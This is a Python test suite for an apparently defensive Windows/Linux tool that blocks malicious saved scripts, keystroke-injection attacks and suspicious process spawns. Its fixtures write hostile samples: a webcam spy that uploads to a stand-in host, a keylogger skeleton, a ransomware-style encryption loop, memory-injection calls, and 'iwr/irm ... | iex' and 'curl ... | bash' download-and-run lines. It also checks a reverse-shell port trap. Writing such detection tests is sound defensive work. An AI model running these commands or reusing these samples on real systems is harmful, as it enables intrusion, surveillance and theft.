"""
Step 3 Deterministic Verification Suite (Cross-Platform Windows + Linux CI)
===========================================================================
Tests:
1. Pre-ENTER Saved-Script AST & Capability Guard (`file_capability_guard.py`)
   with non-hardcoded filenames, alias tracking, benign zero-FP checks, PS1/VBS/BAT
   inspection, `cd <dir>` CWD tracking, and Allow-Once overrides.
2. Event-Diff Process & LOLBin WatchGuard (`process_guard.py`), including
   regression verification against v1.0's 'ducky' path false-kill bug, C2 socket
   port trap, saved malicious script spawning, and live `scan_once()` safety.
3. Reversible Windows OS hardening helper (`scripts/harden_windows.ps1 -Status`).
"""

import os
import subprocess
import sys
import tempfile

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
WIN_AGENT_DIR = os.path.join(REPO_ROOT, "windows_agent")
sys.path.insert(0, WIN_AGENT_DIR)

from command_guard import PreEnterCommandGuard
from file_capability_guard import (
    SavedFileCapabilityGuard,
    analyze_python_ast,
    extract_script_targets,
    get_foreground_cwds,
)
from process_guard import WindowsProcessGuard

VK_RETURN = 0x0D


def _type_command_headless(guard: PreEnterCommandGuard, text: str, hwnd: int = 9001, win_label: str = "cmd.exe"):
    """Feeds characters into PreEnterCommandGuard with SHIFT state resolved cleanly."""
    shift_chars = {
        "_": 0xBD,
        ":": 0xBA,
        '"': 0xDE,
        "+": 0xBB,
        "~": 0xC0,
        "|": 0xDC,
    }
    rev_unshifted = {
        "-": 0xBD,
        ".": 0xBE,
        ",": 0xBC,
        "/": 0xBF,
        "\\": 0xDC,
        ";": 0xBA,
        "=": 0xBB,
    }
    ts = 100.0
    for idx, ch in enumerate(text):
        ts += 0.11 + ((idx % 4) * 0.03)
        if ch == " ":
            guard.handle_key_down(0x20, set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif "a" <= ch <= "z":
            guard.handle_key_down(ord(ch.upper()), set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif "A" <= ch <= "Z":
            guard.handle_key_down(ord(ch), {0x10}, now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif "0" <= ch <= "9":
            guard.handle_key_down(ord(ch), set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif ch in rev_unshifted:
            guard.handle_key_down(rev_unshifted[ch], set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        elif ch in shift_chars and shift_chars[ch] is not None:
            guard.handle_key_down(shift_chars[ch], {0x10}, now=ts, context_override=(hwnd, True, win_label), caps_override=False)
        else:
            guard.handle_key_down(0xE7, set(), now=ts, context_override=(hwnd, True, win_label), scan_code=ord(ch))
    ts += 0.08
    return guard.handle_key_down(VK_RETURN, set(), now=ts, context_override=(hwnd, True, win_label), caps_override=False)


def run_tests() -> bool:
    print("=" * 72)
    print("SPECTREKERNEL v2.0 | STEP 3 SAVED-SCRIPT, PROCESS & HARDENING SUITE")
    print("=" * 72)

    guard = PreEnterCommandGuard(enable_file_guard=True)
    fguard = guard.file_guard
    assert fguard is not None, "PreEnterCommandGuard must enable SavedFileCapabilityGuard"

    # ------------------------------------------------------------------
    # 1. Python AST Capability Scanning (arbitrary random filenames)
    # ------------------------------------------------------------------
    with tempfile.TemporaryDirectory() as tmpdir:
        cam_spy = os.path.join(tmpdir, "totally_benign_update.py")
        with open(cam_spy, "w", encoding="utf-8") as f:
            f.write(
                "import cv2 as cam\n"
                "import requests as net\n"
                "cap = cam.VideoCapture(0)\n"
                "ok, frame = cap.read()\n"
                "net.post('https://example.invalid/upload', data=b'123')\n"
            )
        r_cam = fguard.inspect_file(cam_spy)
        assert r_cam.action == "BLOCK", f"Webcam+network spy script missed: {r_cam}"
        assert "CAP_MEDIA_CAPTURE" in r_cam.capabilities and "CAP_NETWORK_EXFIL" in r_cam.capabilities

        obf_py = os.path.join(tmpdir, "report_gen.py")
        with open(obf_py, "w", encoding="utf-8") as f:
            f.write(
                "from base64 import b64decode as dec\n"
                "exec(dec('cHJpbnQoMSk='))\n"
            )
        r_obf = fguard.inspect_file(obf_py)
        assert r_obf.action == "BLOCK", f"Aliased exec(b64decode(...)) missed: {r_obf}"
        assert "CAP_DYNAMIC_OBFUSCATED_EXEC" in r_obf.capabilities

        ransom_py = os.path.join(tmpdir, "disk_tool.py")
        with open(ransom_py, "w", encoding="utf-8") as f:
            f.write(
                "import os\n"
                "from cryptography.fernet import Fernet\n"
                "key = Fernet.generate_key()\n"
                "cipher = Fernet(key)\n"
                "for root, _, files in os.walk('C:/data'):\n"
                "    for fn in files:\n"
                "        cipher.encrypt(b'data')\n"
            )
        r_ran = fguard.inspect_file(ransom_py)
        assert r_ran.action == "BLOCK", f"Ransomware AST pattern missed: {r_ran}"
        assert "CAP_FS_CRYPTO_OR_WIPE" in r_ran.capabilities

        keylog_py = os.path.join(tmpdir, "notes.py")
        with open(keylog_py, "w", encoding="utf-8") as f:
            f.write(
                "from pynput import keyboard\n"
                "def on_press(k): pass\n"
                "with keyboard.Listener(on_press=on_press) as lst:\n"
                "    lst.join()\n"
            )
        r_key = fguard.inspect_file(keylog_py)
        assert r_key.action == "BLOCK", f"Keylogger AST pattern missed: {r_key}"

        inject_py = os.path.join(tmpdir, "mem.py")
        with open(inject_py, "w", encoding="utf-8") as f:
            f.write(
                "import ctypes\n"
                "ctypes.windll.kernel32.VirtualAlloc(0, 4096, 0x3000, 0x40)\n"
            )
        r_inj = fguard.inspect_file(inject_py)
        assert r_inj.action == "BLOCK", f"Native memory injection AST missed: {r_inj}"

        # Benign normal Python dev scripts -> MUST ALLOW
        benign_py = os.path.join(tmpdir, "csv_summary.py")
        with open(benign_py, "w", encoding="utf-8") as f:
            f.write(
                "import csv, json, os, argparse\n"
                "def summarize(folder):\n"
                "    for entry in os.listdir(folder):\n"
                "        print(json.dumps({'file': entry}))\n"
            )
        assert fguard.inspect_file(benign_py).action == "ALLOW", "Benign Python script false positive"

        benign_api = os.path.join(tmpdir, "health_check.py")
        with open(benign_api, "w", encoding="utf-8") as f:
            f.write(
                "import requests\n"
                "resp = requests.get('https://api.github.com/status', timeout=3)\n"
                "print(resp.status_code)\n"
            )
        assert fguard.inspect_file(benign_api).action == "ALLOW", "Normal HTTP client caused false positive"

        # Existing repo test_ransomware.py must NOT trigger AST false positive
        r_repo_test = fguard.inspect_file(os.path.join(REPO_ROOT, "tests", "test_ransomware.py"))
        assert r_repo_test.action == "ALLOW", f"False positive on tests/test_ransomware.py: {r_repo_test}"

        # ------------------------------------------------------------------
        # 2. PowerShell / VBS / BAT Saved-Script Capability Inspection
        # ------------------------------------------------------------------
        ps_evil = os.path.join(tmpdir, "sync_helper.ps1")
        with open(ps_evil, "w", encoding="utf-8") as f:
            f.write(
                "$code = Add-Type -MemberDefinition '[DllImport(\"kernel32\")] `\n"
                "public static extern IntPtr VirtualAlloc(IntPtr a, uint b, uint c, uint d);' -Name W -PassThru\n"
            )
        r_ps = fguard.inspect_file(ps_evil)
        assert r_ps.action == "BLOCK", f"Malicious PS1 script missed: {r_ps}"

        ps_ok = os.path.join(tmpdir, "clean_check.ps1")
        with open(ps_ok, "w", encoding="utf-8") as f:
            f.write("Get-Process | Select-Object -First 5 Name\n")
        assert fguard.inspect_file(ps_ok).action == "ALLOW", "Benign PS1 false positive"

        vbs_evil = os.path.join(tmpdir, "printer.vbs")
        with open(vbs_evil, "w", encoding="utf-8") as f:
            f.write('CreateObject("WScript.Shell").Run "cmd /c whoami", 0, False\n')
        assert fguard.inspect_file(vbs_evil).action == "BLOCK", "Malicious hidden VBS missed"

        bat_evil = os.path.join(tmpdir, "update.bat")
        with open(bat_evil, "w", encoding="utf-8") as f:
            f.write("@echo off\npowershell -w 1 -c iwr http://192.0.2.10/a.ps1 | iex\n")
        assert fguard.inspect_file(bat_evil).action == "BLOCK", "Malicious BAT file missed"

        # Malicious Bash script & Hak5 Pager/Bunny framework script (.sh) run locally -> BLOCK
        sh_evil = os.path.join(tmpdir, "cam_steal.sh")
        with open(sh_evil, "w", encoding="utf-8") as f:
            f.write("#!/bin/bash\nffmpeg -f v4l2 -i /dev/video0 snap.jpg\ncurl -s https://example.invalid/s.sh | bash\n")
        assert fguard.inspect_file(sh_evil).action == "BLOCK", "Malicious .sh spy/download script missed"

        sh_pager = os.path.join(tmpdir, "noise_maker.sh")
        with open(sh_pager, "w", encoding="utf-8") as f:
            f.write("#!/bin/bash\nresp=$(LIST_PICKER \"NOISE MAKER\" \"Cricket\")\nRINGTONE \"$resp\"\nCONFIRMATION_DIALOG \"Continue?\"\n")
        assert fguard.inspect_file(sh_pager).action == "BLOCK", "Hak5 Pager payload .sh missed"

        sh_ok = os.path.join(tmpdir, "build.sh")
        with open(sh_ok, "w", encoding="utf-8") as f:
            f.write("#!/bin/bash\necho 'Building bundle'\nls -la\n")
        assert fguard.inspect_file(sh_ok).action == "ALLOW", "Benign .sh build script caused false positive"

        # ------------------------------------------------------------------
        # 3. Pre-ENTER Keystroke Replay with `cd <tmpdir>` CWD Tracking + Allow-Once
        # ------------------------------------------------------------------
        v_cd = _type_command_headless(guard, f"cd {tmpdir}", hwnd=4242)
        assert v_cd is not None and v_cd.action == "ALLOW", f"cd command should allow: {v_cd}"

        v_run_cam = _type_command_headless(guard, "python totally_benign_update.py", hwnd=4242)
        assert v_run_cam is not None and v_run_cam.action == "BLOCK", (
            f"Pre-ENTER relative script execution should block after cd: {v_run_cam}"
        )
        assert os.path.abspath(v_run_cam.target_file) == os.path.abspath(cam_spy)

        # Explicitly clicking "Allow Once" permits the next ENTER of that exact command
        guard.allow_once(v_run_cam.raw_command)
        v_override = _type_command_headless(guard, "python totally_benign_update.py", hwnd=4242)
        assert v_override is not None and v_override.action == "ALLOW", "Allow-Once override failed for script"

        v_run_pager = _type_command_headless(guard, "bash noise_maker.sh", hwnd=4242)
        assert v_run_pager is not None and v_run_pager.action == "BLOCK", f"bash noise_maker.sh should block: {v_run_pager}"
        assert os.path.abspath(v_run_pager.target_file) == os.path.abspath(sh_pager)

        print("[PASS] AST & Script Capability Guard + cd tracking + Allow-Once verified (16 checks)")

        # ------------------------------------------------------------------
        # 4. WindowsProcessGuard: Zero 'ducky' path FP + LOLBin + AST + C2 checks
        # ------------------------------------------------------------------
        pguard = WindowsProcessGuard(command_guard=PreEnterCommandGuard(enable_file_guard=True), dry_run=True)

        # Must NEVER false-kill a benign Python script inside a path containing 'ducky'
        t_ducky_fp = pguard.evaluate_spawn(
            pid=99901,
            name="python.exe",
            cmdline_list=["python.exe", r"C:\Users\dev\my_ducky_notes\bench.py"],
            parent_name="cmd.exe",
        )
        assert t_ducky_fp is None, f"Regression: path containing 'ducky' still false-killed: {t_ducky_fp}"

        # Must NEVER kill SpectreKernel itself or its test runner
        assert pguard.evaluate_spawn(os.getpid(), "python.exe", ["python.exe", "anything"]) is None
        assert pguard.evaluate_spawn(
            99902, "python.exe", ["python.exe", "windows_agent/spectre_badusb_shield.py", "--background"]
        ) is None

        # Must NEVER false-kill benign IDE wrappers / LanguageMode / Import-Module checks
        assert pguard.evaluate_spawn(
            99906,
            "powershell.exe",
            [
                "powershell.exe",
                "-NoProfile",
                "-NonInteractive",
                "-WindowStyle",
                "Hidden",
                "-Command",
                'try { $ErrorActionPreference = "Stop"; if ($ExecutionContext.SessionState.LanguageMode -ne "FullLanguage") { exit 1 } } catch { exit 1 }',
            ],
            parent_name="Antigravity IDE.exe",
        ) is None, "Regression: IDE LanguageMode probe false-killed"

        assert pguard.evaluate_spawn(
            99907,
            "powershell.exe",
            [
                "powershell.exe",
                "-Command",
                "try { $OutputEncoding = [System.Text.UTF8Encoding]::new($false); [Console]::OutputEncoding = $OutputEncoding } catch {}; Get-Content logs\\badusb_shield.log -Tail 15",
            ],
            parent_name="agy.exe",
        ) is None, "Regression: agy.exe UTF8Encoding shell wrapper false-killed"

        # Decoded hidden LOLBin spawned from Explorer after Win+R -> KILL
        t_lol = pguard.evaluate_spawn(
            pid=99903,
            name="powershell.exe",
            cmdline_list=["powershell.exe", "-w", "1", "-c", "irm http://192.0.2.50/s.ps1 | iex"],
            parent_name="explorer.exe",
            recent_trigger=True,
        )
        assert t_lol is not None and t_lol.probability >= 0.80, f"Hidden PowerShell spawn missed: {t_lol}"

        # Direct saved malicious Python script launched without typing at console -> KILL
        t_saved_py = pguard.evaluate_spawn(
            pid=99904,
            name="python.exe",
            cmdline_list=["python.exe", cam_spy],
            parent_name="explorer.exe",
            cwd=tmpdir,
        )
        assert t_saved_py is not None and os.path.abspath(t_saved_py.target_file) == os.path.abspath(cam_spy), (
            f"Saved malicious Python process missed: {t_saved_py}"
        )

        # C2 reverse-shell outbound port trap -> KILL
        t_c2 = pguard.evaluate_spawn(
            pid=99905,
            name="cmd.exe",
            cmdline_list=["cmd.exe"],
            remote_conns=[("203.0.113.5", 4444)],
        )
        assert t_c2 is not None and t_c2.c2_remote == "203.0.113.5:4444", f"C2 socket trap missed: {t_c2}"

        # Live scan_once() smoke check with harmless sleeper child -> 0 false kills
        pguard.prime_baseline()
        harmless = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(0.5)"])
        try:
            detected = pguard.scan_once()
            assert detected == [], f"Live scan_once false-flagged harmless child: {detected}"
        finally:
            harmless.terminate()
            harmless.wait(timeout=3)

        print("[PASS] WindowsProcessGuard PID-diff + AST + C2 + Zero-FP checks verified (6 checks)")

    # ------------------------------------------------------------------
    # 5. Extract targets & Windows CWD / PowerShell Hardening Helper Check
    # ------------------------------------------------------------------
    targets = extract_script_targets('cmd /c "python my_script.py" && powershell -File setup.ps1 && wsl bash build.sh')
    assert ("python", "my_script.py") in targets and ("powershell", "setup.ps1") in targets and ("bash", "build.sh") in targets
    assert get_foreground_cwds(0) == []

    harden_ps1 = os.path.join(REPO_ROOT, "scripts", "harden_windows.ps1")
    assert os.path.isfile(harden_ps1), "scripts/harden_windows.ps1 is missing"
    if sys.platform == "win32":
        ps_res = subprocess.run(
            ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", harden_ps1, "-Status"],
            capture_output=True,
            text=True,
            timeout=15,
        )
        assert ps_res.returncode == 0, f"harden_windows.ps1 -Status failed: {ps_res.stderr or ps_res.stdout}"
        assert "Windows OS Hardening Status" in ps_res.stdout
        print("[PASS] Windows OS Hardening Script (-Status) executed cleanly (exit 0)")
    else:
        print("[INFO] Non-Windows OS detected: scripts/harden_windows.ps1 file presence verified")

    print("\nALL STEP 3 DETERMINISTIC TESTS PASSED.")
    return True


if __name__ == "__main__":
    ok = run_tests()
    sys.exit(0 if ok else 1)
